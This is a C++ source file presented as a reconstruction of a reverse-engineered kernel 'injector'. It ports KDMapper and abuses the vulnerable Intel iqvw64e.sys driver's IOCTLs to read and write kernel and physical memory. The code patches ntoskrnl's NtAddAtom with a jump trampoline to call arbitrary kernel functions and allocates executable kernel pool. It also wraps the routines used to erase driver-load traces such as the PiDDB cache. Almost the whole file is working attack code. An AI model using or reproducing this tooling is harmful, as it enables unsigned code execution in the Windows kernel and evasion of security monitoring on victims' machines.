/*
 * [OpenPotassium] Reconstructed 1:1 from B3 Stage-2 Injector (`stage2_injector_Potassium.exe.gz`)
 * Source SHA-256 : 12fe0e2720df0f258a99ff6be63512008949cd1e2b4b551d5b9011d85602d934
 * Origin VA      : @0x140009910..0x1400196cf (KDMapper / Intel iQVW64.SYS BYOVD Pipeline)
 * Confidence     : ALTA (0.95 - VMP3 callsites resolved via Unicorn; sub_140014620 ABI
 *                  corrected to 9 args: arg5=destroy_header, arg9=out_status)
 * Pending Blocks : 0 (Note: PiDDB / HashBucket / MmUnloaded / WdFilter byte signatures come from open-source KDMapper)
 */

#include "injector_types.hpp"
#include <winternl.h>
#include <cstddef>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <cwchar>
#include <fstream>
#include <memory>
#include <sstream>
#include <string>
#include <vector>

// @0x140054e90, @0x140054e98
HANDLE   g_IntelDeviceHandle = INVALID_HANDLE_VALUE;
uint64_t g_NtOsKrnlBase = 0;

// @0x140054ea0..@0x140054ef0: Lazy-cached kernel symbol addresses
static uint64_t g_NtAddAtomAddr = 0;           // @0x140054ed8
static uint64_t g_ExAllocatePoolWithTag = 0;   // @0x140054f28
static uint64_t g_ExAllocatePool2 = 0;         // Win10 2004+ executable pool allocator
static uint64_t g_ExFreePoolAddr = 0;          // @0x140054ed0
static std::wstring g_CachedServiceName;       // @0x140054ef0 (generated once by sub_140009910)

extern "C" NTSTATUS NTAPI RtlAdjustPrivilege(ULONG Privilege, BOOLEAN Enable, BOOLEAN CurrentThread, PBOOLEAN Enabled);
extern "C" NTSTATUS NTAPI ZwLoadDriver(PUNICODE_STRING DriverServiceName);
extern "C" NTSTATUS NTAPI ZwUnloadDriver(PUNICODE_STRING DriverServiceName);
extern "C" NTSTATUS NTAPI ZwQuerySystemInformation(SYSTEM_INFORMATION_CLASS SystemInformationClass, PVOID SystemInformation, ULONG SystemInformationLength, PULONG ReturnLength);
extern "C" void NTAPI RtlInitUnicodeString(PUNICODE_STRING DestinationString, PCWSTR SourceString);

// ---------------------------------------------------------------------------
// Kernel structures used by the trace-clearing routines.  The layouts match
// TheCruZ/kdmapper's `nt.hpp` (B3 is a customised port of that project) and are
// re-verified here against B3's own constant displacements: PiDDBCacheEntry's
// lookup key is built at +0x10/+0x20, HashBucketEntry::DriverName is read at
// +0x08/+0x10, and RTL_AVL_TABLE::DeleteCount is read/written at +0x40.
// ---------------------------------------------------------------------------
namespace nt {

struct RTL_BALANCED_LINKS {
    RTL_BALANCED_LINKS* Parent;        // +0x00
    RTL_BALANCED_LINKS* LeftChild;     // +0x08
    RTL_BALANCED_LINKS* RightChild;    // +0x10
    CHAR                Balance;       // +0x18
    UCHAR               Reserved[3];   // +0x19
};

struct RTL_AVL_TABLE {
    RTL_BALANCED_LINKS BalancedRoot;          // +0x00 (0x20 with tail padding)
    PVOID              OrderedPointer;        // +0x20
    ULONG              WhichOrderedElement;   // +0x28
    ULONG              NumberGenericTableElements; // +0x2C
    ULONG              DepthOfTree;           // +0x30
    PVOID              RestartKey;            // +0x38
    ULONG              DeleteCount;           // +0x40  <- @0x14000ffff / @0x14001001d
    PVOID              CompareRoutine;        // +0x48
    PVOID              AllocateRoutine;       // +0x50
    PVOID              FreeRoutine;           // +0x58
    PVOID              TableContext;          // +0x60
};

struct PiDDBCacheEntry {
    LIST_ENTRY     List;                 // +0x00
    UNICODE_STRING DriverName;           // +0x10
    ULONG          TimeDateStamp;        // +0x20
    NTSTATUS       LoadStatus;           // +0x24
    char           _0x0028[16];          // +0x28
};

struct HashBucketEntry {
    HashBucketEntry* Next;               // +0x00
    UNICODE_STRING   DriverName;         // +0x08
    ULONG            CertHash[5];        // +0x18
};

// Upstream nt.hpp `_RTL_PROCESS_MODULE_INFORMATION` / `_RTL_PROCESS_MODULES`.
// B3 reads OffsetToFileName at entry+0x26 and FullPathName at entry+0x28, with
// a 0x128-byte stride and the array starting at buffer+0x08 (@0x1400195f5/@0x14001960a).
struct RTL_PROCESS_MODULE_INFORMATION {
    HANDLE Section;                      // +0x00
    PVOID  MappedBase;                   // +0x08
    PVOID  ImageBase;                    // +0x10
    ULONG  ImageSize;                    // +0x18
    ULONG  Flags;                        // +0x1C
    USHORT LoadOrderIndex;               // +0x20
    USHORT InitOrderIndex;               // +0x22
    USHORT LoadCount;                    // +0x24
    USHORT OffsetToFileName;             // +0x26
    UCHAR  FullPathName[256];            // +0x28
};

struct RTL_PROCESS_MODULES {
    ULONG NumberOfModules;               // +0x00
    RTL_PROCESS_MODULE_INFORMATION Modules[1]; // +0x08
};

// Upstream nt.hpp `_SYSTEM_HANDLE` / `_SYSTEM_HANDLE_INFORMATION_EX`.  B3 reads
// Object at entry+0x00, UniqueProcessId at +0x08 and HandleValue at +0x10
// (@0x14000d8d6/@0x14000d8db/@0x14000d8e0), matching this layout.
struct SYSTEM_HANDLE {
    PVOID  Object;                       // +0x00
    HANDLE UniqueProcessId;              // +0x08
    HANDLE HandleValue;                  // +0x10
    ULONG  GrantedAccess;                // +0x18
    USHORT CreatorBackTraceIndex;        // +0x1C
    USHORT ObjectTypeIndex;              // +0x1E
    ULONG  HandleAttributes;             // +0x20
    ULONG  Reserved;                     // +0x24
};

struct SYSTEM_HANDLE_INFORMATION_EX {
    ULONG_PTR     HandleCount;           // +0x00
    ULONG_PTR     Reserved;              // +0x08
    SYSTEM_HANDLE Handles[1];            // +0x10
};
using PSYSTEM_HANDLE_INFORMATION_EX = SYSTEM_HANDLE_INFORMATION_EX*;

constexpr auto SystemExtendedHandleInformation = 64;

}  // namespace nt

static_assert(offsetof(nt::PiDDBCacheEntry, DriverName) == 0x10, "B3 key layout");
static_assert(offsetof(nt::PiDDBCacheEntry, TimeDateStamp) == 0x20, "B3 key layout");
static_assert(offsetof(nt::HashBucketEntry, DriverName) == 0x08, "B3 bucket layout");
static_assert(offsetof(nt::RTL_AVL_TABLE, DeleteCount) == 0x40, "B3 DeleteCount");
static_assert(sizeof(nt::SYSTEM_HANDLE) == 0x28, "B3 handle entry layout");
static_assert(offsetof(nt::SYSTEM_HANDLE, UniqueProcessId) == 0x08, "B3 handle layout");
static_assert(offsetof(nt::SYSTEM_HANDLE, HandleValue) == 0x10, "B3 handle layout");
static_assert(offsetof(nt::SYSTEM_HANDLE_INFORMATION_EX, Handles) == 0x10, "B3 handle array");
static_assert(sizeof(nt::RTL_PROCESS_MODULE_INFORMATION) == 0x128, "B3 module stride");
static_assert(offsetof(nt::RTL_PROCESS_MODULE_INFORMATION, OffsetToFileName) == 0x26, "B3 module name offset");
static_assert(offsetof(nt::RTL_PROCESS_MODULES, Modules) == 0x08, "B3 module array");

// @0x140005f60..0x140006122: Converts uint32 error code to decimal ASCII string (base-10 division)
std::string format_inject_error_code(uint32_t err_code) {
    char buf[16];
    char* p = buf + sizeof(buf);
    if (err_code < 10) {                       // @0x140005f86
        *--p = static_cast<char>('0' + err_code);
    } else {
        uint32_t v = err_code;
        while (v >= 10) {
            uint32_t q = v / 10;
            uint32_t rem = v % 10;
            *--p = static_cast<char>('0' + rem);
            v = q;
        }
        if (v > 0) {
            *--p = static_cast<char>('0' + v);
        }
    }
    return std::string(p, buf + sizeof(buf));
}

// @0x140009910..0x140009b90: Generates random wide driver name of length `10 + (rand() % 20)`
static std::wstring generate_random_driver_name() {
    if (!g_CachedServiceName.empty()) {        // @0x140009949
        return g_CachedServiceName;
    }
    static constexpr const wchar_t kAlphabet[] = L"abcdefghijklmnopqrstuvwxyz";
    const int len = 10 + (rand() % 20);        // @0x14000997f..0x14000999c (imul 0x66666667 = /20, +0xa)
    std::wstring name;
    name.reserve(len);
    for (int i = 0; i < len; ++i) {
        name.push_back(kAlphabet[rand() % 26]);
    }
    g_CachedServiceName = name;
    return g_CachedServiceName;
}

// @0x140009bb0..0x140009d52: Builds `%TEMP%\\<random_driver_name>`
static std::wstring build_temp_driver_path() {
    wchar_t temp_path[0x105] = {};             // @0x140009be1
    const DWORD len = GetTempPathW(0x105, temp_path); // @0x140009bf9
    if (len == 0 || len > 0x104) {             // @0x140009bff
        return L"";
    }
    if (len > 0 && temp_path[len - 1] == L'\\') { // @0x140009c11
        temp_path[len - 1] = L'\0';
    }
    return std::wstring(temp_path) + L"\\" + generate_random_driver_name();
}

// @0x14000cad0..0x14000cb78: Intel `\\.\Nal` IOCTL `0x80862007` case `0x33` (CopyMemory)
bool intel_nal_copy_memory(void* dst, void* src, uint64_t size) {
    if (!dst || !src || !size) {               // @0x14000cae9..0x14000caf6
        return false;
    }
#pragma pack(push, 1)
    struct {
        uint64_t case_number;                  // +0x00: 0x33 (@0x14000cb39)
        uint64_t reserved;                     // +0x08
        uint64_t source;                       // +0x10 (@0x14000cafb)
        uint64_t destination;                  // +0x18 (@0x14000cb1c)
        uint64_t length;                       // +0x20 (@0x14000cb27)
    } pkt{};
#pragma pack(pop)
    pkt.case_number = 0x33ULL;
    pkt.source = reinterpret_cast<uint64_t>(src);
    pkt.destination = reinterpret_cast<uint64_t>(dst);
    pkt.length = size;

    DWORD bytes_ret = 0;
    return DeviceIoControl(g_IntelDeviceHandle, 0x80862007u, &pkt, 0x28u, &bytes_ret, 0, &bytes_ret, nullptr) != FALSE; // @0x14000cb41
}

// @0x14000cb90..0x14000cfbe: Maps physical memory via Intel case `0x19` -> writes via `0x33` -> unmaps via `0x1A`
bool intel_write_readonly_memory(uint64_t dst, void* src, uint64_t size) {
    if (!dst || !src) {                        // @0x14000cbb5..0x14000cbc1
        return false;
    }
    // Case 0x25: GetPhysicalAddress(dst)
#pragma pack(push, 1)
    struct {
        uint64_t case_number;                  // +0x00: 0x25 (@0x14000cbd1)
        uint64_t reserved;                     // +0x08
        uint64_t phys_out;                     // +0x10 (@0x14000cc1b)
        uint64_t virt_in;                      // +0x18 (@0x14000cbd9)
    } phys_req{};
#pragma pack(pop)
    phys_req.case_number = 0x25ULL;
    phys_req.virt_in = dst;

    DWORD dummy = 0;
    if (!DeviceIoControl(g_IntelDeviceHandle, 0x80862007u, &phys_req, 0x20u, nullptr, 0, &dummy, nullptr)) { // @0x14000cc0e
        MessageBoxA(nullptr, "Failed to translate virtual address", "Driver", MB_ICONERROR); // @0x14000cf98
        return false;
    }

    if (phys_req.phys_out == 0) {
        MessageBoxA(nullptr, "Failed to map physical space", "Driver", MB_ICONERROR); // @0x14000cd9c
        return false;
    }

    // Case 0x19: MmMapIoSpace(phys_out, size, MmNonCached) -> mapped_va.
    // iqvw64e layout (disassembly @0x1158e -> @0x12ac0 / @0x115b5 -> @0x121c0):
    //   +0x10 dword status (out: 0 on success, 0xC86A8004 on failure)
    //   +0x18 qword mapped VA (out)
    //   +0x20 qword physical address (in)
    //   +0x28 dword length (in)
#pragma pack(push, 1)
    struct {
        uint64_t case_number;                  // +0x00: 0x19 (@0x14000cc38) / 0x1A (@0x14000cdcd)
        uint64_t reserved;                     // +0x08
        uint32_t status;                       // +0x10 (@0x14000cc7a)
        uint32_t reserved14;                   // +0x14
        uint64_t mapped_va;                    // +0x18 (@0x14000cc40 / @0x14000cdd5)
        uint64_t physical_address;             // +0x20 (@0x14000cc30)
        uint32_t length;                       // +0x28
        uint32_t reserved2c;                   // +0x2c
    } map_req{};
#pragma pack(pop)
    map_req.case_number = 0x19ULL;
    map_req.physical_address = phys_req.phys_out;
    map_req.length = static_cast<uint32_t>(size);

    uint64_t mapped = 0;
    if (DeviceIoControl(g_IntelDeviceHandle, 0x80862007u, &map_req, 0x30u, nullptr, 0, &dummy, nullptr) && // @0x14000cc74
        map_req.status == 0 && map_req.mapped_va != 0) {
        mapped = map_req.mapped_va;
    }
    if (!mapped) {
        MessageBoxA(nullptr, "Failed to map physical space", "Driver", MB_ICONERROR);
        return false;
    }

    const bool ok = intel_nal_copy_memory(reinterpret_cast<void*>(mapped), src, size); // @0x14000cdb1

    // Case 0x1A: MmUnmapIoSpace(mapped, size)
    map_req.case_number = 0x1AULL;
    map_req.status = 0;
    map_req.physical_address = 0;
    map_req.length = static_cast<uint32_t>(size);
    DeviceIoControl(g_IntelDeviceHandle, 0x80862007u, &map_req, 0x30u, nullptr, 0, &dummy, nullptr); // @0x14000ce09
    return ok;
}

// @0x14000d540..0x14000d809: Resolves an export RVA inside a kernel module
// (upstream: intel_driver::GetKernelModuleExport).  Reads the DOS/NT headers
// through the Nal CopyMemory IOCTL, allocates the export directory with
// VirtualAlloc and compares each name with `_stricmp`.
uint64_t get_kernel_module_export(uint64_t mod_base, const std::string& name) { // original: sub_14000d540
    if (!mod_base) return 0;                   // @0x14000d564
    IMAGE_DOS_HEADER dos{};                    // @0x14000d59f (0x40 bytes)
    if (!intel_nal_copy_memory(&dos, reinterpret_cast<void*>(mod_base), sizeof(dos)) ||
        dos.e_magic != IMAGE_DOS_SIGNATURE) {  // @0x14000d5b2..@0x14000d5d0
        return 0;
    }
    IMAGE_NT_HEADERS64 nt{};                   // @0x14000d5e8 (0x108 bytes)
    if (!intel_nal_copy_memory(&nt, reinterpret_cast<void*>(mod_base + dos.e_lfanew), sizeof(nt)) ||
        nt.Signature != IMAGE_NT_SIGNATURE) {  // @0x14000d5e8..@0x14000d618
        return 0;
    }
    const auto& exp_dir = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!exp_dir.VirtualAddress || !exp_dir.Size) return 0; // @0x14000d618..@0x14000d630

    void* export_data = VirtualAlloc(nullptr, exp_dir.Size, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE); // @0x14000d641
    if (!intel_nal_copy_memory(export_data, reinterpret_cast<void*>(mod_base + exp_dir.VirtualAddress), exp_dir.Size)) { // @0x14000d65c /* original: sub_14000cad0 */
        VirtualFree(export_data, 0, MEM_RELEASE); // @0x14000d665
        return 0;
    }

    const uint64_t delta = reinterpret_cast<uint64_t>(export_data) - exp_dir.VirtualAddress; // @0x14000d678
    const auto* exp = static_cast<const IMAGE_EXPORT_DIRECTORY*>(export_data);
    const auto* name_table = reinterpret_cast<const uint32_t*>(exp->AddressOfNames + delta);
    const auto* ordinal_table = reinterpret_cast<const uint16_t*>(exp->AddressOfNameOrdinals + delta);
    const auto* function_table = reinterpret_cast<const uint32_t*>(exp->AddressOfFunctions + delta);

    for (uint32_t i = 0; i < exp->NumberOfNames; ++i) { // @0x14000d690
        const std::string current_function_name(
            reinterpret_cast<const char*>(name_table[i] + delta)); // @0x14000d6b0..@0x14000d6dd
        if (_stricmp(current_function_name.c_str(), name.c_str()) != 0) continue; // @0x14000d6e2

        const uint32_t function_rva = function_table[ordinal_table[i]]; // @0x14000d6e9..@0x14000d6f6
        if (function_rva <= 0x1000) {
            // Wrong function address?  B3/upstream return without freeing the
            // export buffer here (the leak is present in both).
            return 0;                          // @0x14000d6fb
        }
        const uint64_t function_address = mod_base + function_rva; // @0x14000d6fd
        if (function_address >= mod_base + exp_dir.VirtualAddress &&
            function_address <= mod_base + exp_dir.VirtualAddress + exp_dir.Size) {
            VirtualFree(export_data, 0, MEM_RELEASE); // @0x14000d71f (forwarded export)
            return 0;
        }
        VirtualFree(export_data, 0, MEM_RELEASE); // @0x14000d72e
        return function_address;                  // @0x14000d768
    }
    VirtualFree(export_data, 0, MEM_RELEASE);     // @0x14000d747
    return 0;
}

// @0x140019510..0x1400196cb: Queries `SystemModuleInformation (0x0B)` and returns
// the ImageBase of the module whose FullPathName + OffsetToFileName matches
// `module_name` case-insensitively (upstream: kdmUtils::GetKernelModuleAddress).
uint64_t get_kernel_module_address(const std::string& module_name) { // original: sub_140019510
    ULONG buffer_size = 0;
    void* buffer = nullptr;

    NTSTATUS status = ZwQuerySystemInformation(
        static_cast<SYSTEM_INFORMATION_CLASS>(0x0Bu), buffer, buffer_size, &buffer_size); // @0x140019540
    while (status == static_cast<NTSTATUS>(0xC0000004L)) {            // STATUS_INFO_LENGTH_MISMATCH
        if (buffer) VirtualFree(buffer, 0, MEM_RELEASE);              // @0x140019560
        buffer = VirtualAlloc(nullptr, buffer_size, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE); // @0x140019578
        status = ZwQuerySystemInformation(
            static_cast<SYSTEM_INFORMATION_CLASS>(0x0Bu), buffer, buffer_size, &buffer_size); // @0x140019594
    }

    uint64_t result = 0;
    if (status < 0) {                                                 // @0x1400195a0
        if (buffer) VirtualFree(buffer, 0, MEM_RELEASE);              // @0x1400195b5
    } else if (buffer) {                                              // @0x1400195c1
        const auto* modules = static_cast<const nt::RTL_PROCESS_MODULES*>(buffer);
        for (ULONG i = 0; i < modules->NumberOfModules; ++i) {        // @0x1400195e1
            const std::string current_module_name(
                reinterpret_cast<const char*>(modules->Modules[i].FullPathName) +
                modules->Modules[i].OffsetToFileName);                // @0x14001960a..@0x140019630
            if (_stricmp(current_module_name.c_str(), module_name.c_str()) != 0) continue; // @0x140019656
            result = reinterpret_cast<uint64_t>(modules->Modules[i].ImageBase); // @0x1400196a9
            break;
        }
        VirtualFree(buffer, 0, MEM_RELEASE);                          // @0x14001967a
    }
    return result;                                                    // @0x140019694
}

// @0x140013800..0x140013994: Executes `kernel_func(arg1)` by temporarily patching `ntoskrnl!NtAddAtom`
// with the 12-byte trampoline `48 B8 <addr64> FF E0` (`mov rax, kernel_func; jmp rax`) via physical write.
template<typename Ret, typename... Args>
static bool call_kernel_function_via_nt_add_atom(Ret* out_ret, uint64_t kernel_func, Args... args) { // original: sub_140013800
    if (!kernel_func) return false;            // @0x140013824
    HMODULE ntdll = GetModuleHandleA("ntdll.dll"); // @0x140013835
    if (!ntdll) return false;
    auto user_nt_add_atom = reinterpret_cast<Ret(NTAPI*)(Args...)>(GetProcAddress(ntdll, "NtAddAtom")); // @0x14001384d
    if (!user_nt_add_atom) return false;

    if (!g_NtAddAtomAddr) {                    // @0x140013886
        g_NtAddAtomAddr = get_kernel_module_export(g_NtOsKrnlBase, "NtAddAtom"); // @0x1400138d8
    }
    if (!g_NtAddAtomAddr) return false;

    uint8_t jmp_stub[12] = {0x48, 0xB8};       // @0x14001385f
    std::memcpy(jmp_stub + 2, &kernel_func, sizeof(kernel_func)); // @0x14001386d
    jmp_stub[10] = 0xFF;                       // @0x140013866
    jmp_stub[11] = 0xE0;

    uint8_t orig_bytes[12] = {};
    if (!intel_nal_copy_memory(orig_bytes, reinterpret_cast<void*>(g_NtAddAtomAddr), sizeof(orig_bytes))) { // @0x140013912 /* original: sub_14000cad0 */
        return false;
    }
    if (orig_bytes[0] == jmp_stub[0] && orig_bytes[1] == jmp_stub[1] &&
        orig_bytes[10] == jmp_stub[10] && orig_bytes[11] == jmp_stub[11]) { // @0x14001391b..0x140013941
        return false;
    }

    if (!intel_write_readonly_memory(g_NtAddAtomAddr, jmp_stub, sizeof(jmp_stub))) { // @0x140013953 /* original: sub_14000cb90 */
        return false;
    }
    if constexpr (std::is_void_v<Ret>) {
        user_nt_add_atom(args...);
        if (out_ret) {}
    } else {
        Ret r = user_nt_add_atom(args...);     // @0x14001395f
        if (out_ret) *out_ret = r;
    }
    // Always restore the patched prologue.  If the restore fails the system
    // would keep executing the trampoline for every later NtAddAtom caller.
    const bool restored = intel_write_readonly_memory(g_NtAddAtomAddr, orig_bytes, sizeof(orig_bytes)); // @0x14001396d
    if (!restored) {
        // Best-effort second attempt before reporting failure.
        (void)intel_write_readonly_memory(g_NtAddAtomAddr, orig_bytes, sizeof(orig_bytes));
        return false;
    }
    return true;
}

// @0x14000cfc0..0x14000d328: `ExAllocatePoolWithTag` wrapper via `sub_140013800`
uint64_t kernel_ex_allocate_pool_with_tag(int pool_type, size_t size, uint32_t tag) {
    if (!size) return 0;                       // @0x14000cfef
    if (!g_ExAllocatePoolWithTag) {
        g_ExAllocatePoolWithTag = get_kernel_module_export(g_NtOsKrnlBase, "ExAllocatePoolWithTag"); // @0x14000d05f
    }
    if (!g_ExAllocatePoolWithTag) {
        MessageBoxA(nullptr, "Failed to find ExAllocatePoolWithTag", "Driver", MB_ICONERROR); // @0x14000d1b5
        return 0;
    }
    uint64_t addr = 0;
    call_kernel_function_via_nt_add_atom(&addr, g_ExAllocatePoolWithTag, pool_type, size, tag);
    return addr;
}

// Allocates executable non-paged pool for the mapped image.  On Windows 10
// 2004+ ExAllocatePool2(POOL_FLAG_NON_PAGED_EXECUTE) is preferred; the legacy
// ExAllocatePoolWithTag(NonPagedPool) path is the fallback for older kernels.
static uint64_t kernel_ex_allocate_executable_pool(size_t size, uint32_t tag) {
    if (!size) return 0;
    if (!g_ExAllocatePool2) {
        g_ExAllocatePool2 = get_kernel_module_export(g_NtOsKrnlBase, "ExAllocatePool2");
    }
    if (g_ExAllocatePool2) {
        uint64_t addr = 0;
        // POOL_FLAG_NON_PAGED_EXECUTE == 0x80
        if (call_kernel_function_via_nt_add_atom(&addr, g_ExAllocatePool2,
                                                 static_cast<uint64_t>(0x80),
                                                 static_cast<uint64_t>(size),
                                                 static_cast<uint64_t>(tag)) &&
            addr != 0) {
            return addr;
        }
    }
    return kernel_ex_allocate_pool_with_tag(0 /*NonPagedPool*/, size, tag);
}

// @0x14000d330..0x14000d537: `ExFreePool` wrapper via `sub_140013800`
bool kernel_ex_free_pool(uint64_t addr) {
    if (!addr) return false;                   // @0x14000d343
    if (!g_ExFreePoolAddr) {
        g_ExFreePoolAddr = get_kernel_module_export(g_NtOsKrnlBase, "ExFreePool"); // @0x14000d3b0
    }
    if (!g_ExFreePoolAddr) {
        MessageBoxA(nullptr, "Failed to find ExFreePool", "Driver", MB_ICONERROR); // @0x14000d507
        return false;
    }
    uint64_t dummy = 0;
    return call_kernel_function_via_nt_add_atom(&dummy, g_ExFreePoolAddr, addr); // @0x14000d532
}

// @0x14000e280..0x14000e651: `ExAcquireResourceExclusiveLite(Resource)` via the NtAddAtom trampoline
// (wait hard-coded TRUE at @0x14000e620). Failure string `Failed to find ExAcquireResourceExclusiveLite`.
bool kernel_ex_acquire_resource_exclusive(void* Resource) { // original: sub_14000e280
    if (!Resource) return false;                                                  // @0x14000e2af
    static uint64_t kernel_ExAcquireResourceExclusiveLite =
        get_kernel_module_export(g_NtOsKrnlBase, "ExAcquireResourceExclusiveLite");          // @0x14000e31f, guard @0x140054f20
    if (!kernel_ExAcquireResourceExclusiveLite) {
        MessageBoxA(nullptr, "Failed to find ExAcquireResourceExclusiveLite", "Driver", MB_ICONERROR); // @0x14000e4db
        return false;
    }
    // @0x14000e341..0x14000e64d: inline copy of the CallKernelFunction trampoline
    static uint64_t nt_add_atom = get_kernel_module_export(g_NtOsKrnlBase, "NtAddAtom");     // @0x140054ef8, guard @0x140054f40
    uint64_t hNtdll = reinterpret_cast<uint64_t>(GetModuleHandleA("ntdll.dll"));  // @0x14000e512
    if (!hNtdll) return false;
    auto user_nt_add_atom = reinterpret_cast<BOOLEAN(NTAPI*)(void*, BOOLEAN)>(
        GetProcAddress(reinterpret_cast<HMODULE>(hNtdll), "NtAddAtom"));          // @0x14000e527
    if (!user_nt_add_atom || !nt_add_atom) return false;

    uint8_t orig[12];
    if (!intel_nal_copy_memory(orig, reinterpret_cast<void*>(nt_add_atom), sizeof(orig))) return false;            // @0x14000e5d3
    uint8_t stub[12] = {0x48, 0xB8};                                              // `mov rax, imm64; jmp rax`
    *reinterpret_cast<uint64_t*>(stub + 2) = kernel_ExAcquireResourceExclusiveLite;
    stub[10] = 0xFF; stub[11] = 0xE0;
    if (orig[0] == stub[0] && orig[1] == stub[1] &&
        orig[10] == stub[10] && orig[11] == stub[11]) return false;               // @0x14000e5e0..0x14000e602

    if (!intel_write_readonly_memory(nt_add_atom, stub, sizeof(stub))) return false;            // @0x14000e613
    const BOOLEAN ok = user_nt_add_atom(Resource, TRUE);                          // @0x14000e625
    const bool restored = intel_write_readonly_memory(nt_add_atom, orig, sizeof(orig));         // @0x14000e636
    return restored && ok != FALSE;                                               // @0x14000e643..0x14000e64d
}

// @0x14000e660..0x14000ea11: `ExReleaseResourceLite(Resource)` via the NtAddAtom trampoline.
// Returns the result of the final trampoline restore (AL from @0x14000e9e4); every
// failure path jumps to `xor al, al` (@0x14000e8b7).
bool kernel_ex_release_resource(void* Resource) { // original: sub_14000e660
    if (!Resource) return false;                                                  // @0x14000e68f
    static uint64_t kernel_ExReleaseResourceLite =
        get_kernel_module_export(g_NtOsKrnlBase, "ExReleaseResourceLite");                   // @0x14000e704, guard @0x140054f54
    if (!kernel_ExReleaseResourceLite) {
        MessageBoxA(nullptr, "Failed to find ExReleaseResourceLite", "Driver", MB_ICONERROR); // @0x14000e8b2
        return false;
    }
    static uint64_t nt_add_atom = get_kernel_module_export(g_NtOsKrnlBase, "NtAddAtom");     // @0x140054f10, guard @0x140054f08
    uint64_t hNtdll = reinterpret_cast<uint64_t>(GetModuleHandleA("ntdll.dll"));  // @0x14000e8c6
    if (!hNtdll) return false;
    auto user_nt_add_atom = reinterpret_cast<void(NTAPI*)(void*)>(
        GetProcAddress(reinterpret_cast<HMODULE>(hNtdll), "NtAddAtom"));          // @0x14000e8da
    if (!user_nt_add_atom || !nt_add_atom) return false;

    uint8_t orig[12];
    if (!intel_nal_copy_memory(orig, reinterpret_cast<void*>(nt_add_atom), sizeof(orig))) return false;            // @0x14000e986
    uint8_t stub[12] = {0x48, 0xB8};
    *reinterpret_cast<uint64_t*>(stub + 2) = kernel_ExReleaseResourceLite;
    stub[10] = 0xFF; stub[11] = 0xE0;
    if (orig[0] == stub[0] && orig[1] == stub[1] &&
        orig[10] == stub[10] && orig[11] == stub[11]) return false;               // @0x14000e993..0x14000e9b5

    if (!intel_write_readonly_memory(nt_add_atom, stub, sizeof(stub))) return false;            // @0x14000e9c6
    user_nt_add_atom(Resource);                                                   // @0x14000e9d6
    return intel_write_readonly_memory(nt_add_atom, orig, sizeof(orig));                        // @0x14000e9e4
}

// @0x14000ea20..0x14000ede7: `RtlDeleteElementGenericTableAvl(Table, Buffer)` via the NtAddAtom trampoline
bool kernel_rtl_delete_avl_element(void* Table, void* Buffer) {
    if (!Table) return false;                                                     // @0x14000ea65
    static uint64_t kernel_RtlDeleteElementGenericTableAvl =
        get_kernel_module_export(g_NtOsKrnlBase, "RtlDeleteElementGenericTableAvl");         // @0x14000eac5, guard @0x140054f64
    if (!kernel_RtlDeleteElementGenericTableAvl) {
        MessageBoxA(nullptr, "Failed to find RtlDeleteElementGenericTableAvl", "Driver", MB_ICONERROR); // @0x14000ec7d
        return false;
    }
    static uint64_t nt_add_atom = get_kernel_module_export(g_NtOsKrnlBase, "NtAddAtom");     // @0x140054f58, guard @0x140054f60
    uint64_t hNtdll = reinterpret_cast<uint64_t>(GetModuleHandleA("ntdll.dll"));  // @0x14000ec91
    if (!hNtdll) return false;
    auto user_nt_add_atom = reinterpret_cast<BOOLEAN(NTAPI*)(void*, void*)>(
        GetProcAddress(reinterpret_cast<HMODULE>(hNtdll), "NtAddAtom"));          // @0x14000eca9
    if (!user_nt_add_atom || !nt_add_atom) return false;

    uint8_t orig[12];
    if (!intel_nal_copy_memory(orig, reinterpret_cast<void*>(nt_add_atom), sizeof(orig))) return false;            // @0x14000ed55
    uint8_t stub[12] = {0x48, 0xB8};
    *reinterpret_cast<uint64_t*>(stub + 2) = kernel_RtlDeleteElementGenericTableAvl;
    stub[10] = 0xFF; stub[11] = 0xE0;
    if (orig[0] == stub[0] && orig[1] == stub[1] &&
        orig[10] == stub[10] && orig[11] == stub[11]) return false;               // @0x14000ed5e..0x14000ed80

    if (!intel_write_readonly_memory(nt_add_atom, stub, sizeof(stub))) return false;            // @0x14000ed8d
    const BOOLEAN ok = user_nt_add_atom(Table, Buffer);                           // @0x14000ed9c
    const bool restored = intel_write_readonly_memory(nt_add_atom, orig, sizeof(orig));         // @0x14000edad
    return restored && ok != FALSE;                                               // @0x14000edb2..0x14000edbc
}

// @0x14000edf0..0x14000f1b6: `RtlLookupElementGenericTableAvl(Table, Buffer)` via the NtAddAtom trampoline
void* kernel_rtl_lookup_avl_element(void* Table, void* Buffer) {
    if (!Table) return nullptr;                                                   // @0x14000ee2f
    static uint64_t kernel_RtlLookupElementGenericTableAvl =
        get_kernel_module_export(g_NtOsKrnlBase, "RtlLookupElementGenericTableAvl");         // @0x14000ee95, guard @0x140054f3c
    if (!kernel_RtlLookupElementGenericTableAvl) {
        MessageBoxA(nullptr, "Failed to find RtlLookupElementGenericTableAvl", "Driver", MB_ICONERROR); // @0x14000f04d
        return nullptr;
    }
    static uint64_t nt_add_atom = get_kernel_module_export(g_NtOsKrnlBase, "NtAddAtom");     // @0x140054f68, guard @0x140054f38
    uint64_t hNtdll = reinterpret_cast<uint64_t>(GetModuleHandleA("ntdll.dll"));  // @0x14000f083
    if (!hNtdll) return nullptr;
    auto user_nt_add_atom = reinterpret_cast<void*(NTAPI*)(void*, void*)>(
        GetProcAddress(reinterpret_cast<HMODULE>(hNtdll), "NtAddAtom"));          // @0x14000f097
    if (!user_nt_add_atom || !nt_add_atom) return nullptr;

    uint8_t orig[12];
    if (!intel_nal_copy_memory(orig, reinterpret_cast<void*>(nt_add_atom), sizeof(orig))) return nullptr;          // @0x14000f143
    uint8_t stub[12] = {0x48, 0xB8};
    *reinterpret_cast<uint64_t*>(stub + 2) = kernel_RtlLookupElementGenericTableAvl;
    stub[10] = 0xFF; stub[11] = 0xE0;
    if (orig[0] == stub[0] && orig[1] == stub[1] &&
        orig[10] == stub[10] && orig[11] == stub[11]) return nullptr;             // @0x14000f150..0x14000f172

    if (!intel_write_readonly_memory(nt_add_atom, stub, sizeof(stub))) return nullptr;          // @0x14000f183
    void* out = user_nt_add_atom(Table, Buffer);                                  // @0x14000f196
    const bool restored = intel_write_readonly_memory(nt_add_atom, orig, sizeof(orig));         // @0x14000f1a7
    return restored ? out : nullptr;                                               // @0x14000f1ac
}

